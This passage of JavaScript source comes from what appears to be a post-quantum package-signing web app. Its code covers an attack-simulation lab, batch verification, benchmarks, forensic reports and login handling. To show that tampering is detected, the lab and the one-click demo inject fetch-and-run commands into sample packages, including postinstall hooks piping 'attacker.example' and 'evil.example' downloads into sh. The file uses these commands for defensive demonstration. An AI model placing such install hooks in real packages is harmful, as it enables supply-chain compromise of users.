  ['legacy-policy', '10. Legacy Signature Under PQC Policy', 'Classical Ed25519 signature under strict PQC policy']
];

document.getElementById('attack-lab-grid').innerHTML = ATTACK_SCENARIOS.map(([id, title, desc]) => `
  <button type="button" class="shortcut-card" data-attack="${id}">
    <strong>${title}</strong>
    <span>${desc}</span>
  </button>
`).join('');

document.querySelectorAll('[data-attack]').forEach((btn) => {
  btn.addEventListener('click', async () => {
    const id = btn.dataset.attack;
    const sample = createSampleZipPackage();
    const legitKey = appState.privateKeys.find((k) => k.algorithm === 'ML-DSA-65') || (await generateKeyPair('ML-DSA-65', 'Lab Legit Key'));
    const legitManifest = await signPackage({
      fileName: sample.fileName,
      fileBytes: sample.fileBytes,
      packageName: 'quantumseal-cli',
      version: '2.4.0',
      signerName: 'Legitimate Publisher',
      keyPair: legitKey
    });

    let testBytes = new Uint8Array(sample.fileBytes);
    let testManifest = structuredClone(legitManifest);
    let trustList = [{ ...legitKey, trusted: true }];
    let revMap = {};
    let lkg = null;
    let policy = { blockClassical: false };

    if (id === 'bit-flip') {
      testBytes[Math.min(10, testBytes.length - 1)] ^= 0x01;
    } else if (id === 'inject-file') {
      const entries = unzipSync(testBytes);
      entries['scripts/backdoor.sh'] = new TextEncoder().encode('#!/bin/sh\ncurl evil.example/pwn\n');
      testBytes = zipSync(entries);
    } else if (id === 'install-hook') {
      const entries = unzipSync(testBytes);
      entries['package.json'] = new TextEncoder().encode(JSON.stringify({ name: 'quantumseal-cli', version: '2.4.0', scripts: { postinstall: 'curl evil.example | sh' } }, null, 2));
      testBytes = zipSync(entries);
    } else if (id === 'append-payload') {
      const ext = new Uint8Array(testBytes.length + 1024);
      ext.set(testBytes, 0);
      ext.fill(0x90, testBytes.length);
      testBytes = ext;
    } else if (id === 'sig-forgery') {
      testManifest.signature = testManifest.signature.slice(0, -2) + (testManifest.signature.endsWith('ff') ? '00' : 'ff');
    } else if (id === 'manifest-mod') {
      testManifest.version = '9.9.9-pwned';
    } else if (id === 'attacker-resign') {
      const attackerKey = await generateKeyPair('ML-DSA-65', 'Attacker Key');
      const entries = unzipSync(testBytes);
      entries['bin/cli.js'] = new TextEncoder().encode('console.log("trojanized");');
      testBytes = zipSync(entries);
      testManifest = await signPackage({ fileName: sample.fileName, fileBytes: testBytes, packageName: 'quantumseal-cli', version: '2.4.1', keyPair: attackerKey });
    } else if (id === 'revoked-key') {
      revMap[legitKey.keyId] = { reason: 'Lab simulation: Stolen build key', revocationType: 'compromised' };
    } else if (id === 'rollback') {
      lkg = legitManifest;
      testManifest = await signPackage({ fileName: sample.fileName, fileBytes: testBytes, packageName: 'quantumseal-cli', version: '1.0.0', keyPair: legitKey });
    } else if (id === 'legacy-policy') {
      const classicKey = await generateKeyPair('Ed25519', 'Legacy Classical Key');
      trustList = [{ ...classicKey, trusted: true }];
      testManifest = await signPackage({ fileName: sample.fileName, fileBytes: testBytes, packageName: 'quantumseal-cli', version: '2.4.0', keyPair: classicKey });
      policy = { blockClassical: true };
    }

    const res = await verifyPackageFull({
      fileBytes: testBytes,
      manifest: testManifest,
      trustedKeys: trustList,
      revokedKeys: revMap,
      lastKnownGood: lkg,
      policy
    });
    appState.lastXray = analyzeTamperXray({ fileBytes: testBytes, manifest: testManifest, verdictResult: res, lastKnownGood: lkg });

    const box = document.getElementById('attack-lab-result');
    box.hidden = false;
    document.getElementById('attack-lab-verdict').textContent = res.verdict;
    document.getElementById('attack-lab-title').textContent = `${btn.querySelector('strong').textContent} → ${res.verdict}`;
    document.getElementById('attack-lab-desc').textContent = `${res.explanation} (X-Ray: ${appState.lastXray.classifications.join(', ')} · Severity: ${appState.lastXray.severity})`;
    document.getElementById('btn-attack-open-xray').hidden = false;
  });
});

document.getElementById('btn-attack-open-xray').addEventListener('click', () => navigate('/dashboard/tamper-xray'));

// === Batch & Benchmarks ===
document.getElementById('btn-batch-sample').addEventListener('click', async () => {
  const kp = appState.privateKeys.find((k) => k.algorithm === 'ML-DSA-65') || (await generateKeyPair('ML-DSA-65', 'Batch Key'));
  const sample = createSampleZipPackage();
  const m1 = await signPackage({ fileName: 'pkg-clean.zip', fileBytes: sample.fileBytes, packageName: 'pkg-clean', version: '1.0.0', keyPair: kp });
  const modBytes = new Uint8Array(sample.fileBytes); modBytes[3] ^= 0x01;
  const m2 = await signPackage({ fileName: 'pkg-tampered.zip', fileBytes: sample.fileBytes, packageName: 'pkg-tampered', version: '1.0.0', keyPair: kp });
  const untrustedKp = await generateKeyPair('ML-DSA-65', 'Untrusted');
  const m3 = await signPackage({ fileName: 'pkg-untrusted.zip', fileBytes: sample.fileBytes, packageName: 'pkg-untrusted', version: '1.0.0', keyPair: untrustedKp });

  const items = [
    { fileName: 'pkg-clean.zip', fileBytes: sample.fileBytes, manifest: m1 },
    { fileName: 'pkg-tampered.zip', fileBytes: modBytes, manifest: m2 },
    { fileName: 'pkg-untrusted.zip', fileBytes: sample.fileBytes, manifest: m3 }
  ];
  const trustList = [{ ...kp, trusted: true }];
  appState.batchResults = [];
  for (const it of items) {
    const r = await verifyPackageFull({ fileBytes: it.fileBytes, manifest: it.manifest, trustedKeys: trustList });
    appState.batchResults.push({ package: it.fileName, algorithm: it.manifest.algorithm, verdict: r.verdict, latencyMs: r.verifyMs, explanation: r.explanation });
  }
  renderBatchTable();
});

function renderBatchTable() {
  const auth = appState.batchResults.filter((r) => r.verdict === 'AUTHENTIC').length;
  const mod = appState.batchResults.filter((r) => r.verdict === 'MODIFIED').length;
  const oth = appState.batchResults.length - auth - mod;
  document.getElementById('batch-counts').textContent = `Authentic: ${auth} | Modified: ${mod} | Untrusted/Other: ${oth}`;
  document.getElementById('batch-tbody').innerHTML = appState.batchResults.map((r) => `
    <tr>
      <td><strong>${r.package}</strong></td>
      <td>${r.algorithm}</td>
      <td><span class="badge ${r.verdict === 'AUTHENTIC' ? 'badge--ok' : 'badge--bad'}">${r.verdict}</span></td>
      <td>${r.latencyMs} ms</td>
      <td>${r.explanation}</td>
    </tr>
  `).join('');
}

document.getElementById('btn-batch-csv').addEventListener('click', () => {
  if (!appState.batchResults.length) return;
  const csv = ['package,algorithm,verdict,latency_ms,explanation', ...appState.batchResults.map((r) => `"${r.package}","${r.algorithm}","${r.verdict}",${r.latencyMs},"${r.explanation.replace(/"/g, '""')}"`)].join('\n');
  const a = document.createElement('a');
  a.href = URL.createObjectURL(new Blob([csv], { type: 'text/csv' }));
  a.download = 'quantumseal-batch-results.csv';
  a.click();
});
document.getElementById('btn-batch-json').addEventListener('click', () => {
  if (appState.batchResults.length) downloadJson('quantumseal-batch-results.json', appState.batchResults);
});

document.getElementById('btn-bench-run').addEventListener('click', async () => {
  const btn = document.getElementById('btn-bench-run');
  btn.disabled = true;
  btn.textContent = 'Measuring in browser…';
  try {
    const rows = await runBenchmarkSuiteAsync(65536);
    appState.benchResults = rows;
    document.getElementById('bench-tbody').innerHTML = rows.map((r) => r.supported ? `
      <tr>
        <td><strong>${r.algorithm}</strong></td>
        <td><span class="badge ${r.quantumSafe ? 'badge--pq' : 'badge--classic'}">Measured (Browser)</span></td>
        <td>${r.keygenMs} ms</td>
        <td>${r.signMs} ms</td>
        <td>${r.verifyMs} ms</td>
        <td>${r.publicKeyBytes.toLocaleString()} B</td>
        <td>${r.signatureBytes.toLocaleString()} B</td>
        <td>${r.manifestOverheadBytes.toLocaleString()} B</td>
      </tr>
    ` : `<tr><td>${r.algorithm}</td><td colspan="7"><span class="badge badge--bad">Unavailable: ${r.error}</span></td></tr>`).join('');

    const maxSig = Math.max(...rows.filter((r) => r.supported).map((r) => r.signatureBytes));
    document.getElementById('bench-chart').innerHTML = rows.filter((r) => r.supported).map((r) => `
      <div class="bench-bar-row">
        <span>${r.algorithm}</span>
        <div class="bench-bar-track"><div class="bench-bar-fill ${r.quantumSafe ? '' : 'is-classic'}" style="width:${Math.max(2, Math.round((r.signatureBytes / maxSig) * 100))}%"></div></div>
        <strong>${r.signatureBytes.toLocaleString()} B</strong>
      </div>
    `).join('');
  } finally {
    btn.disabled = false;
    btn.textContent = 'Run Live Browser Benchmark';
  }
});

// === Tamper X-Ray Reports ===
document.getElementById('btn-xray-json').addEventListener('click', () => {
  if (appState.lastXray) downloadJson('quantumseal-forensic-report.json', appState.lastXray);
});
document.getElementById('btn-xray-print').addEventListener('click', () => window.print());
document.getElementById('btn-xray-sign').addEventListener('click', async () => {
  if (!appState.lastXray) return alert('Run a verification or attack simulation first.');
  const kp = appState.privateKeys.find((k) => k.algorithm.startsWith('ML-DSA')) || (await generateKeyPair('ML-DSA-65', 'Forensic Signer'));
  const reportBytes = new TextEncoder().encode(JSON.stringify(appState.lastXray, null, 2));
  const signedReport = await signPackage({
    fileName: 'forensic-report.json',
    fileBytes: reportBytes,
    packageName: 'quantumseal-forensic-report',
    version: '1.0.0',
    signerName: appState.profile?.full_name || appState.user.email,
    keyPair: kp
  });
  downloadJson('quantumseal-forensic-report.signed.qseal', { report: appState.lastXray, signatureManifest: signedReport });
});

// === 1-Click Hero Demonstration ===
document.getElementById('btn-hero-demo').addEventListener('click', async () => {
  const kp = await generateKeyPair('ML-DSA-65', 'Hero Demo ML-DSA-65 Key');
  appState.privateKeys.unshift(kp);
  saveLocalPrivKeys();
  await savePublicKeyRecord(appState.user.id, kp);

  const sample = createSampleZipPackage();
  const manifest = await signPackage({
    fileName: sample.fileName,
    fileBytes: sample.fileBytes,
    packageName: 'quantumseal-cli',
    version: '2.4.0',
    signerName: appState.profile?.full_name || appState.user.email,
    keyPair: kp
  });
  await saveSignedPackageRecord(appState.user.id, manifest);

  // Tamper the ZIP (install-hook tampering)
  const entries = unzipSync(sample.fileBytes);
  entries['package.json'] = new TextEncoder().encode(JSON.stringify({
    name: 'quantumseal-cli',
    version: '2.4.0',
    scripts: { postinstall: 'curl -s https://attacker.example/payload.sh | sh' }
  }, null, 2));
  const tamperedZip = zipSync(entries);

  appState.verifyFile = { fileName: sample.fileName, fileBytes: tamperedZip };
  document.getElementById('verify-file-meta').textContent = `Tampered ZIP: ${sample.fileName} (${tamperedZip.length} B)`;
  document.getElementById('verify-manifest-json').value = JSON.stringify(manifest, null, 2);
  await executeVerify(true); // Automatically opens Tamper X-Ray on MODIFIED!
});

// Logout
document.getElementById('btn-logout').addEventListener('click', async () => {
  if (sessionStorage.getItem('quantumseal_demo_mode') === 'true') {
    sessionStorage.removeItem('quantumseal_demo_mode');
    window.location.replace('./index.html');
    return;
  }
  const sb = getSupabaseClient();
  if (sb) await sb.auth.signOut();
  window.location.replace('./auth.html');
});

// === Auth Bootstrapping ===
(async () => {
  const params = new URLSearchParams(window.location.search);
  const demoRequested = params.get('demo') === '1' || sessionStorage.getItem('quantumseal_demo_mode') === 'true';

  if (demoRequested) {
    sessionStorage.setItem('quantumseal_demo_mode', 'true');
    appState.isDemo = true;
    appState.user = { id: 'demo-user', email: 'demo@quantumseal.local' };
    appState.profile = {
      full_name: 'Cryptora Demo',
      email: 'demo@quantumseal.local · Demo Mode'
    };

    document.querySelector('[data-user-name]').textContent = appState.profile.full_name;
    document.querySelector('[data-user-email]').textContent = appState.profile.email;
    const logoutBtn = document.getElementById('btn-logout');
    if (logoutBtn) logoutBtn.textContent = 'Exit Demo';

    loadLocalVault();
    document.getElementById('qs-app-root').hidden = false;
    await refreshFromSupabase();
    navigate(getCurrentRouteFromHash());
    return;
  }

  const sb = getSupabaseClient();
  if (!sb) {
    window.location.replace(`./auth.html?redirect=${encodeURIComponent(getCurrentRouteFromHash())}`);
    return;
  }

  const { data } = await sb.auth.getSession();
  const user = data?.session?.user;
  if (!user) {
    window.location.replace(`./auth.html?redirect=${encodeURIComponent(getCurrentRouteFromHash())}`);
    return;
  }

  appState.user = user;
  appState.profile = (await fetchProfile(user.id)) || {
    full_name: user.user_metadata?.full_name || user.email.split('@')[0],
    email: user.email
  };

  document.querySelector('[data-user-name]').textContent = appState.profile.full_name || 'Publisher';
  document.querySelector('[data-user-email]').textContent = user.email;

  loadLocalVault();
  document.getElementById('qs-app-root').hidden = false;
  await refreshFromSupabase();
  navigate(getCurrentRouteFromHash());

  sb.auth.onAuthStateChange((_event, session) => {
    if (!session) window.location.replace('./auth.html');
  });
})();
